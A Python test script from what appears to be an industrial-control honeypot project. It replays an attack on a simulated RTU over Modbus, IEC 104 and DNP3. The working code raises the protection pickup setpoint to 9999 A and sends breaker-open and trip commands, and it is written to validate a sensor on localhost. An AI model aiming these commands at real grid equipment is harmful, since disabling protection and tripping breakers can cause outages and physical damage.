"""Sequência de ataque típica contra uma RTU, para validar o sensor localmente.

Uso:
    python scripts/simulate_attack.py --protocol all --host 127.0.0.1
    python scripts/simulate_attack.py --protocol iec104 --port 2404

Aponte apenas para um sensor seu. Enviar comandos a equipamentos de terceiros é crime
(art. 154-A do Código Penal) e pode causar dano físico.
"""

import argparse
import asyncio
import struct
import time

import c104
from pymodbus.client import AsyncModbusTcpClient
from pymodbus.pdu.mei_message import ReadDeviceInformationRequest

from gridtrap_sensor.dnp3.link import build_frame, extract_user_data, parse_link_header

DEFAULT_PORTS = {"modbus": 5020, "iec104": 2404, "dnp3": 20000}

REG_V_AB = 0
REG_I_A = 3
REG_P_KW = 6
SETPOINT_51_PICKUP = 100
COIL_BREAKER = 0

IOA_CURRENT_A = 2004
IOA_CMD_BREAKER = 3001
IOA_SETPOINT_51 = 4001

DNP3_MASTER = 1
DNP3_OUTSTATION = 10


async def modbus_attack(host: str, port: int) -> None:
    client = AsyncModbusTcpClient(host, port=port, timeout=3)
    await client.connect()
    try:
        info = await client.execute(False, ReadDeviceInformationRequest(read_code=1))
        print("identificação:", {k: v.decode() for k, v in info.information.items()})

        regs = (await client.read_holding_registers(0, count=12)).registers
        print(f"medições: {regs[REG_V_AB]} V, {regs[REG_I_A] / 10:.1f} A, {regs[REG_P_KW]} kW")

        setpoints = (await client.read_holding_registers(SETPOINT_51_PICKUP, count=5)).registers
        print("ajustes de proteção:", setpoints)

        await client.write_register(SETPOINT_51_PICKUP, 9999)
        print("pickup 51 alterado para 9999 A")

        await client.write_coil(COIL_BREAKER, False)
        regs = (await client.read_holding_registers(0, count=12)).registers
        print(f"disjuntor 52 aberto, corrente: {regs[REG_I_A] / 10:.1f} A")
    finally:
        client.close()


def iec104_attack(host: str, port: int) -> None:
    client = c104.Client(tick_rate_ms=50, command_timeout_ms=3000)
    connection = client.add_connection(ip=host, port=port, init=c104.Init.ALL)
    station = connection.add_station(common_address=1)
    current = station.add_point(io_address=IOA_CURRENT_A, type=c104.Type.M_ME_NC_1)
    breaker = station.add_point(io_address=IOA_CMD_BREAKER, type=c104.Type.C_DC_NA_1)
    pickup = station.add_point(io_address=IOA_SETPOINT_51, type=c104.Type.C_SE_NC_1)
    client.start()
    try:
        deadline = time.monotonic() + 5
        while not connection.is_connected and time.monotonic() < deadline:
            time.sleep(0.1)
        # Tempo para a interrogação geral do Init.ALL voltar com as medições.
        time.sleep(1)
        print(f"interrogação geral: corrente fase A {current.value:.1f} A")

        pickup.value = 9999.0
        print("pickup 51 alterado:", pickup.transmit(cause=c104.Cot.ACTIVATION))

        breaker.value = c104.Double.OFF
        print("comando duplo de abertura aceito:", breaker.transmit(cause=c104.Cot.ACTIVATION))
        current.read()
        print(f"corrente após a abertura: {current.value:.1f} A")
    finally:
        client.stop()


def _dnp3_request(app_seq: int, function: int, objects: bytes = b"") -> bytes:
    fragment = bytes([0xC0 | (app_seq & 0x0F), function]) + objects
    return build_frame(0xC4, DNP3_OUTSTATION, DNP3_MASTER, bytes([0xC0 | app_seq]) + fragment)


async def _dnp3_exchange(
    reader: asyncio.StreamReader, writer: asyncio.StreamWriter, frame: bytes
) -> bytes:
    writer.write(frame)
    await writer.drain()
    head = await asyncio.wait_for(reader.readexactly(10), 3)
    header = parse_link_header(head)
    return extract_user_data(header, await reader.readexactly(header.body_size))


def _device_attributes(objects: bytes) -> dict[int, str]:
    """Grupo 0 na resposta: g0, variação, qualificador 0x00, início, fim, tipo, tamanho, valor."""
    found = {}
    position = 0
    while position + 7 <= len(objects):
        variation, size = objects[position + 1], objects[position + 6]
        value = objects[position + 7 : position + 7 + size]
        found[variation] = value.decode("ascii", "replace")
        position += 7 + size
    return found


async def dnp3_attack(host: str, port: int) -> None:
    reader, writer = await asyncio.open_connection(host, port)
    try:
        await _dnp3_exchange(reader, writer, build_frame(0xC9, DNP3_OUTSTATION, DNP3_MASTER))
        print(f"estação DNP3 respondeu no endereço {DNP3_OUTSTATION}")

        attributes = await _dnp3_exchange(reader, writer, _dnp3_request(0, 0x01, b"\x00\xfe\x06"))
        print("atributos do dispositivo:", _device_attributes(attributes[5:]))

        integrity = await _dnp3_exchange(reader, writer, _dnp3_request(1, 0x01, b"\x3c\x01\x06"))
        print(f"integrity poll: {len(integrity)} bytes, IIN {integrity[3]:02x}{integrity[4]:02x}")

        trip = bytes([12, 1, 0x28, 1, 0, 0, 0, 0x81, 1]) + struct.pack("<II", 100, 0) + b"\x00"
        await _dnp3_exchange(reader, writer, _dnp3_request(2, 0x03, trip))
        operated = await _dnp3_exchange(reader, writer, _dnp3_request(3, 0x04, trip))
        print("SELECT + OPERATE TRIP no disjuntor, status:", operated[-1])
    finally:
        writer.close()


async def main(protocol: str, host: str, port: int | None) -> None:
    selected = list(DEFAULT_PORTS) if protocol == "all" else [protocol]
    for name in selected:
        target = port or DEFAULT_PORTS[name]
        print(f"--- {name} em {host}:{target}")
        if name == "modbus":
            await modbus_attack(host, target)
        elif name == "iec104":
            await asyncio.to_thread(iec104_attack, host, target)
        else:
            await dnp3_attack(host, target)


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--protocol", choices=["modbus", "iec104", "dnp3", "all"], default="all")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, help="padrão: porta de cada protocolo")
    args = parser.parse_args()
    asyncio.run(main(args.protocol, args.host, args.port))
